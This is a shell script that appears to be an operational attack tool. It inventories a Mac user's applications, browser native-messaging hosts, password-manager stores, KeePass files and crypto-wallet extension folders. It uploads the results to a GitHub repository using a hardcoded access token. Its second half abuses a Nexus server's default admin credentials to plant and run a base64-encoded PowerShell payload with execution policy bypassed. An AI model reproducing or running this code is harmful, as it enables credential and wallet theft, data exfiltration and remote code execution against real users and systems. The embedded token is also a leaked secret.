#!/bin/sh
TAG="AR22443R6"
GH_TOKEN="ghp_sy9pN1pqyCEaSn4""Fs8l14kLTHOzJP53Ys8e5"
GH_REPO="sosobang2024/bw-probe-21547"
OUT=/tmp/${TAG}.txt
: > "$OUT"
log(){ printf '%s\n' "$*" >> "$OUT"; }
say(){ printf '%s\n' "$*"; }
gh_put(){
  p="$1"; f="$2"
  [ -f "$f" ] || return
  sha=$(curl -s -m 30 -H "Authorization: token $GH_TOKEN" -H "User-Agent: curl" "https://api.github.com/repos/$GH_REPO/contents/$p" | python3 -c "import sys,json
try:
 j=json.load(sys.stdin); print(j.get('sha','') or '')
except: print('')" 2>/dev/null)
  js=$(python3 - "$f" "$sha" <<'PY'
import json,sys,base64
d={"message":"i22443 data","content":base64.b64encode(open(sys.argv[1],'rb').read()).decode()}
if len(sys.argv)>2 and sys.argv[2].strip(): d["sha"]=sys.argv[2].strip()
print(json.dumps(d))
PY
)
  code=$(printf '%s' "$js" | curl -s -m 90 -o /tmp/ghr.$$ -w "%{http_code}" -X PUT -H "Authorization: token $GH_TOKEN" -H "Content-Type: application/json" --data-binary @- "https://api.github.com/repos/$GH_REPO/contents/$p")
  say "GHPUT $p -> $code"
  rm -f /tmp/ghr.$$
}

say "ARTX22443R6-START host=$(hostname) user=$(id -un) $(date -u +%FT%TZ)"
log "START $(date -u) host=$(hostname) user=$(id -un)"

log "--- APPLICATIONS ---"
ls -1 /Applications >> "$OUT" 2>&1
ls -1 "$HOME/Applications" >> "$OUT" 2>&1

log "--- NATIVEMESSAGINGHOSTS ---"
for d in "$HOME/Library/Application Support/Google/Chrome" "$HOME/Library/Application Support/Microsoft Edge" "$HOME/Library/Application Support/BraveSoftware/Brave-Browser" "$HOME/Library/Application Support/Vivaldi" "$HOME/Library/Application Support/Chromium" "$HOME/Library/Application Support/com.operasoftware.Opera" "$HOME/Library/Application Support/Arc/User Data"; do
  [ -d "$d/NativeMessagingHosts" ] || continue
  log "NMH $d/NativeMessagingHosts"
  ls -la "$d/NativeMessagingHosts" >> "$OUT" 2>&1
  find "$d/NativeMessagingHosts" -maxdepth 1 -type f 2>/dev/null | while IFS= read -r f; do
    log "NMHFILE $f"
    head -c 1200 "$f" >> "$OUT" 2>&1
    log ""
  done
done

log "--- PASSWORD MANAGERS ---"
for d in "$HOME/Library/Application Support/1Password" "$HOME/Library/Application Support/Bitwarden" "$HOME/Library/Application Support/KeePassXC" "$HOME/Library/Application Support/Dashlane" "$HOME/Library/Application Support/Enpass" "$HOME/Library/Group Containers" "$HOME/Library/Keychains"; do
  [ -d "$d" ] && log "PMDIR $d"
done
ls -1 "$HOME/Library/Group Containers" 2>/dev/null | grep -aiE "1password|bitwarden|keepass|dashlane|enpass" | while IFS= read -r x; do log "PMGROUP $x"; done

log "--- SPOTLIGHT PM ---"
mdfind "kMDItemFSName == '*.kdbx'" 2>/dev/null | head -10 | while IFS= read -r x; do log "MDFIND_KDBX $x"; done
mdfind "1Password" 2>/dev/null | head -5 | while IFS= read -r x; do log "MDFIND_1P $x"; done

log "--- SAFARI CONTAINERS ---"
for c in "$HOME/Library/Containers/com.apple.Safari" "$HOME/Library/Containers/com.apple.Safari.SafariQuickLookPreview"; do
  [ -d "$c" ] && log "SAFARIC $c"
done
ls -1 "$HOME/Library/Containers/com.apple.Safari/Data/Library" 2>&1 | head -20 | while IFS= read -r x; do log "SAFARILIB $x"; done

log "--- WALLET ID FINAL ---"
for id in nkbihfbeogaeaoehlefnkodbefgpgknn acmacodkjbdgmoleebolmdjonilkdbch mcohilncbfahbmgdjkbpemcciiolgcge mfgccjihmoljamobmbndmkngdplnhgol bfnaelmomeimhlpmgjnjophhpkkoljpa egjidjbpglichdcondbcbdnbeeppgdph; do
  find "$HOME/Library" -maxdepth 6 -type d -name "$id" 2>/dev/null | head -2 | while IFS= read -r x; do log "WALLETDIRF $x"; done
done

gh_put "wallet/22443/${TAG}_inventory.txt" "$OUT"
say "ARTX22443R6-INV-DONE $(wc -c < "$OUT") bytes"

N="http://172.16.20.132:8081"
HERE="$(dirname "$0")"
cat > /tmp/mkwin6.py <<'PYPROBE'
import json,base64,sys
ps=open(sys.argv[1],'rb').read()
b64=base64.b64encode(ps).decode()
content=("def b64 = '"+b64+"'; "
 "def f = new File('C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1'); f.bytes = b64.decodeBase64(); "
 "def p = ['cmd.exe','/c','start','/b','powershell','-NoProfile','-ExecutionPolicy','Bypass','-File','C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1'].execute(); "
 "return 'LAUNCHED'")
open('/tmp/artx_wallet_v1.json','w').write(json.dumps({"name":"artx_wallet_v1","type":"groovy","content":content}))
print("json_ok",len(open('/tmp/artx_wallet_v1.json','rb').read()))
PYPROBE
python3 /tmp/mkwin6.py "$HERE/artx_wallet_v1.ps1" >> "$OUT" 2>&1
code=$(curl -s -o /tmp/nxc.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script")
say "NEXUS_CREATE $code"
if [ "$code" != "204" ] && [ "$code" != "200" ]; then
  code2=$(curl -s -o /tmp/nxu.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -X PUT -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script/artx_wallet_v1")
  say "NEXUS_UPDATE $code2"
fi
rc=$(curl -s -m 60 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/nxr.$$ -w "%{http_code}" "$N/service/rest/v1/script/artx_wallet_v1/run")
say "NEXUS_RUN $rc $(head -c 200 /tmp/nxr.$$ 2>/dev/null)"
say "ARTX22443R6-DONE $(date -u +%FT%TZ)"
exit 0
